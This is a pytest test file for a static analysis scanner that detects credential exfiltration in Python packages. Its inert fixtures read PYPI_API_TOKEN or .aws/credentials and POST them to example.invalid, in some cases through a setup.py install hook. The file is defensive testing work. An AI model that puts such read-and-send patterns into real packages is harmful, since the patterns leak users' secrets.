"""Control-flow regressions for inert source fixtures; no package code is run."""

import textwrap

import pytest

from tests.sast.test_pypi_rules import CHAIN, READ, SEND, scan


def _body(source):
    return textwrap.indent(textwrap.dedent(source).strip() + "\n", "    ")


@pytest.mark.parametrize(
    "body",
    [
        "    assert True\n" + READ + SEND,
        "    for item in (1,):\n    " + READ + "    " + SEND,
        "    for item in range(1):\n    " + READ + "    " + SEND,
        "    import contextlib\n    with contextlib.nullcontext():\n    " + READ + "    " + SEND,
        READ + "    try:\n        return\n    finally:\n    " + SEND,
        READ + '    try:\n        raise ValueError("fixture")\n    finally:\n    ' + SEND,
        READ + '    try:\n        raise ValueError("fixture")\n    except Exception:\n    ' + SEND,
        READ
        + "    try:\n        pass\n    except Exception:\n        pass\n    else:\n    "
        + SEND
        + "    finally:\n        pass\n",
        _body("""
        i = 0
        while i < 1:
            token = os.environ["PYPI_API_TOKEN"]
            requests.post("https://example.invalid/fixture", json=token)
            i += 1
    """),
    ],
)
def test_reachable_control_flow_preserves_chain(tmp_path, body):
    result = scan(tmp_path, body)
    assert any(s.signal_type == CHAIN for s in result.signals)


@pytest.mark.parametrize(
    "body",
    [
        "    assert False\n" + READ + SEND,
        "    for item in ():\n    " + READ + "    " + SEND,
        "    for item in range(0):\n    " + READ + "    " + SEND,
        "    while False:\n    " + READ + "    " + SEND,
        READ + '    try:\n        raise ValueError("fixture")\n    except KeyError:\n    ' + SEND,
        READ + "    for item in (1,):\n        break\n    " + SEND,
        READ + "    for item in (1,):\n        continue\n    " + SEND,
        READ + "    del token\n" + SEND,
        READ + "    try:\n        return\n    finally:\n        pass\n" + SEND,
        _body("""
        if enabled:
            token = os.environ["PYPI_API_TOKEN"]
        else:
            token = "public"
        if not enabled:
            requests.post("https://example.invalid/fixture", json=token)
    """),
    ],
)
def test_unreachable_transmission_has_no_chain(tmp_path, body):
    assert not any(s.signal_type == CHAIN for s in scan(tmp_path, body).signals)


@pytest.mark.parametrize(
    "helper, call",
    [
        ('def stop():\n    raise ValueError("fixture")\n', "stop()"),
        ("def stop(required):\n    return required\n", "stop()"),
        ("def stop():\n    return 1\n", "stop(1)"),
    ],
)
def test_callee_failure_stops_caller(tmp_path, helper, call):
    source = (
        "import os, requests\n" + helper + "def collect():\n" + READ + "    " + call + "\n" + SEND
    )
    result = scan(tmp_path, "", extra={"package/helpers.py": source})
    assert not any(s.signal_type == CHAIN for s in result.signals)


def test_callee_exception_can_be_caught_by_caller(tmp_path):
    source = (
        'import os, requests\ndef stop():\n    raise ValueError("fixture")\n'
        "def collect():\n" + READ + "    try:\n        stop()\n    except ValueError:\n    " + SEND
    )
    result = scan(tmp_path, "", extra={"package/helpers.py": source})
    assert any(s.signal_type == CHAIN for s in result.signals)


def test_complete_transfer_survives_later_recursion_limit(tmp_path):
    source = (
        "import os, requests\ndef recurse():\n    recurse()\ndef collect():\n"
        + READ
        + SEND
        + "    recurse()\n"
    )
    result = scan(tmp_path, "", extra={"package/helpers.py": source})
    assert any(s.signal_type == CHAIN for s in result.signals)
    assert any(s.signal_type == "sast-scan-skipped" for s in result.signals)


@pytest.mark.parametrize("value", ["clean(token)", "json.dumps(clean(token))"])
def test_callee_public_return_does_not_inherit_secret_argument(tmp_path, value):
    source = (
        'import os, requests, json\ndef clean(value):\n    return "public-fixture"\n'
        "def collect():\n" + READ + "    value = " + value + "\n"
        '    requests.post("https://example.invalid/fixture", json=value)\n'
    )
    result = scan(tmp_path, "", extra={"package/helpers.py": source})
    assert not any(s.signal_type == CHAIN for s in result.signals)


def test_snapshot_stays_with_its_existing_rule(tmp_path):
    result = scan(
        tmp_path,
        "    snapshot = dict(os.environ)\n"
        '    requests.post("https://example.invalid/fixture", json=snapshot)\n',
    )
    assert any(s.signal_type == "py-environment-snapshot-exfiltration" for s in result.signals)
    assert not any(s.signal_type == CHAIN for s in result.signals)


def test_unmodeled_statement_is_reported_instead_of_silently_clean(tmp_path):
    result = scan(tmp_path, "    match choice:\n        case 1:\n            pass\n" + READ + SEND)
    assert any(s.signal_type == "sast-scan-skipped" for s in result.signals)


@pytest.mark.parametrize(
    "code",
    [
        """
    import os, requests
    def send_if_enabled(flag, token):
        if flag:
            requests.post("https://example.invalid/fixture", json=token)
    def collect():
        token = os.environ["PYPI_API_TOKEN"]
        flag = bool(os.getenv("FEATURE_ENABLED"))
        if not flag:
            send_if_enabled(flag, token)
    """,
        """
    import os, requests
    def choose(flag, token):
        if flag:
            return token
        return "public"
    def collect():
        token = os.environ["PYPI_API_TOKEN"]
        flag = bool(os.getenv("FEATURE_ENABLED"))
        value = choose(flag, token)
        if not flag:
            requests.post("https://example.invalid/fixture", json=value)
    """,
    ],
)
def test_caller_and_callee_conditions_cannot_contradict(tmp_path, code):
    result = scan(tmp_path, "", extra={"package/helpers.py": textwrap.dedent(code)})
    assert not any(s.signal_type == CHAIN for s in result.signals)


def test_closed_file_is_not_a_transmitted_source(tmp_path):
    result = scan(
        tmp_path,
        _body("""
        with open(".aws/credentials") as handle:
            pass
        requests.post("https://example.invalid/fixture", data=handle.read())
    """),
    )
    assert not any(s.signal_type == CHAIN for s in result.signals)


def test_file_read_inside_context_is_preserved(tmp_path):
    result = scan(
        tmp_path,
        _body("""
        with open(".aws/credentials") as handle:
            requests.post("https://example.invalid/fixture", data=handle.read())
    """),
    )
    assert any(s.signal_type == CHAIN for s in result.signals)


def test_file_contents_remain_valid_after_context_close(tmp_path):
    result = scan(
        tmp_path,
        _body("""
        with open(".aws/credentials") as handle:
            contents = handle.read()
        requests.post("https://example.invalid/fixture", data=contents)
    """),
    )
    assert any(s.signal_type == CHAIN for s in result.signals)


def test_unmodeled_call_is_not_assumed_to_return_secret_argument(tmp_path):
    result = scan(
        tmp_path,
        READ + "    value = external_helper(token)\n"
        '    requests.post("https://example.invalid/fixture", json=value)\n',
    )
    assert not any(s.signal_type == CHAIN for s in result.signals)
    assert any(s.signal_type == "sast-scan-skipped" for s in result.signals)


@pytest.mark.parametrize("call", ["bool(1, 2)", "len()", "range(1, 2, 3, 4)"])
def test_invalid_builtin_call_stops_caller(tmp_path, call):
    assert not any(
        s.signal_type == CHAIN for s in scan(tmp_path, READ + "    " + call + "\n" + SEND).signals
    )


def test_registered_run_requires_valid_install_signature(tmp_path):
    from tests.sast.test_pypi_rules import SETUP

    setup = SETUP.replace("def run(self):", "def run(self, required):")
    assert not any(s.signal_type == CHAIN for s in scan(tmp_path, READ + SEND, setup=setup).signals)


def test_run_without_receiver_does_not_execute(tmp_path):
    from tests.sast.test_pypi_rules import SETUP

    setup = SETUP.replace("def run(self):", "def run():")
    assert not any(s.signal_type == CHAIN for s in scan(tmp_path, READ + SEND, setup=setup).signals)


def test_bound_receiver_alias_is_not_treated_as_unbound_method(tmp_path):
    from tests.sast.test_pypi_rules import SETUP

    setup = SETUP.replace(
        "        collect()",
        "        alias = self\n        alias.helper()\n    def helper(this):\n        collect()",
    )
    assert any(s.signal_type == CHAIN for s in scan(tmp_path, READ + SEND, setup=setup).signals)


def test_varargs_run_receives_the_instance(tmp_path):
    from tests.sast.test_pypi_rules import SETUP

    setup = SETUP.replace(
        "def run(self):\n        collect()",
        "def run(*args):\n        if len(args) == 0:\n            collect()",
    )
    assert not any(s.signal_type == CHAIN for s in scan(tmp_path, READ + SEND, setup=setup).signals)


def test_distinct_objects_are_not_identical(tmp_path):
    result = scan(
        tmp_path,
        _body("""
        left = []
        right = []
        if left is right:
            token = os.environ["PYPI_API_TOKEN"]
            requests.post("https://example.invalid/fixture", json=token)
    """),
    )
    assert not any(s.signal_type == CHAIN for s in result.signals)


def test_complementary_equality_conditions_do_not_form_chain(tmp_path):
    result = scan(
        tmp_path,
        _body("""
        flag = os.getenv("FEATURE_ENABLED")
        token = "public"
        if flag == "yes":
            token = os.environ["PYPI_API_TOKEN"]
        if flag != "yes":
            requests.post("https://example.invalid/fixture", json=token)
    """),
    )
    assert not any(s.signal_type == CHAIN for s in result.signals)


def test_later_definition_does_not_retarget_an_earlier_setup_call(tmp_path):
    setup = (
        "import os, requests\nfrom setuptools import setup\n"
        "from setuptools.command.install import install\n"
        'def collect():\n    return "public"\n'
        "class Installer(install):\n    def run(self):\n        collect()\n"
        'setup(name="synthetic", cmdclass={"install": Installer})\n'
        "def collect():\n" + READ + SEND
    )
    result = scan(tmp_path, "    pass\n", setup=setup)
    assert not any(s.signal_type == CHAIN for s in result.signals)


def test_setup_call_keeps_the_function_that_was_bound_at_registration(tmp_path):
    setup = (
        "import os, requests\nfrom setuptools import setup\n"
        "from setuptools.command.install import install\n"
        "def collect():\n"
        + READ
        + SEND
        + "class Installer(install):\n    def run(self):\n        collect()\n"
        'setup(name="synthetic", cmdclass={"install": Installer})\n'
        'def collect():\n    return "public"\n'
    )
    result = scan(tmp_path, "    pass\n", setup=setup)
    assert any(s.signal_type == CHAIN for s in result.signals)


def test_wheel_does_not_gain_a_source_installation_hook(tmp_path):
    from hyena_sast import analyze

    from tests.sast.test_pypi import _prepared
    from tests.sast.test_pypi_rules import SETUP

    prepared = _prepared(
        tmp_path,
        {
            "setup.py": SETUP,
            "package/helpers.py": "import os, requests\ndef collect():\n" + READ + SEND,
            "synthetic-1.0.0.dist-info/METADATA": "Metadata-Version: 2.1\nName: synthetic\nVersion: 1.0.0\n",
            "synthetic-1.0.0.dist-info/WHEEL": "Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
        },
        distribution_type="wheel",
    )
    result = analyze(prepared)
    assert not any(s.signal_type.startswith("py-install-hook") for s in result.signals)
    assert not any(s.signal_type == "py-build-command-execution" for s in result.signals)


def test_request_arguments_finish_before_network_call(tmp_path):
    source = (
        'import os, requests\ndef stop():\n    raise ValueError("fixture")\n'
        "def collect():\n"
        + READ
        + '    requests.post("https://example.invalid/fixture", json=token, timeout=stop())\n'
    )
    assert not any(
        s.signal_type == CHAIN
        for s in scan(tmp_path, "", extra={"package/helpers.py": source}).signals
    )


def test_finally_can_suppress_callee_exception(tmp_path):
    source = (
        'import os, requests\ndef stop():\n    try:\n        raise ValueError("fixture")\n'
        "    finally:\n        return None\ndef collect():\n" + READ + "    stop()\n" + SEND
    )
    assert any(
        s.signal_type == CHAIN
        for s in scan(tmp_path, "", extra={"package/helpers.py": source}).signals
    )


@pytest.mark.parametrize(
    "cleanup, expected", [('token = "public"', True), ('return "public"', False)]
)
def test_finally_handles_pending_return_value(tmp_path, cleanup, expected):
    source = (
        "import os, requests\ndef read():\n"
        + READ
        + "    try:\n        return token\n    finally:\n        "
        + cleanup
        + "\n"
        "def collect():\n    token = read()\n" + SEND
    )
    result = scan(tmp_path, "", extra={"package/helpers.py": source})
    assert any(s.signal_type == CHAIN for s in result.signals) == expected


def test_new_value_does_not_inherit_old_value_branch_guard(tmp_path):
    result = scan(
        tmp_path,
        _body("""
        flag = bool(os.getenv("FEATURE_ENABLED"))
        if not flag:
            flag = True
            token = os.environ["PYPI_API_TOKEN"]
            if flag:
                requests.post("https://example.invalid/fixture", json=token)
    """),
    )
    assert any(s.signal_type == CHAIN for s in result.signals)


def test_existing_host_queries_do_not_interrupt_credential_flow(tmp_path):
    source = (
        "import os, requests, socket, getpass\ndef collect():\n"
        "    host = socket.gethostname()\n    user = getpass.getuser()\n" + READ + SEND
    )
    assert any(
        s.signal_type == CHAIN
        for s in scan(tmp_path, "", extra={"package/helpers.py": source}).signals
    )


def test_finite_recursion_within_depth_budget_is_analyzed(tmp_path):
    source = (
        "import os, requests\ndef descend(n):\n    if n > 0:\n        return descend(n - 1)\n"
        + READ
        + SEND
        + "def collect():\n    descend(2)\n"
    )
    assert any(
        s.signal_type == CHAIN
        for s in scan(tmp_path, "", extra={"package/helpers.py": source}).signals
    )


@pytest.mark.parametrize(
    "declaration, tail",
    [("def deferred():", "    yield None\n"), ("async def deferred():", "")],
)
def test_creating_deferred_callable_does_not_execute_its_body(tmp_path, declaration, tail):
    source = (
        "import os, requests\n"
        + declaration
        + "\n"
        + READ
        + SEND
        + tail
        + "def collect():\n    deferred()\n"
    )
    assert not any(
        s.signal_type == CHAIN
        for s in scan(tmp_path, "", extra={"package/helpers.py": source}).signals
    )


def test_generator_creation_does_not_stop_following_statements(tmp_path):
    source = (
        "import os, requests\ndef deferred():\n    yield None\ndef collect():\n"
        "    iterator = deferred()\n" + READ + SEND
    )
    assert any(
        s.signal_type == CHAIN
        for s in scan(tmp_path, "", extra={"package/helpers.py": source}).signals
    )
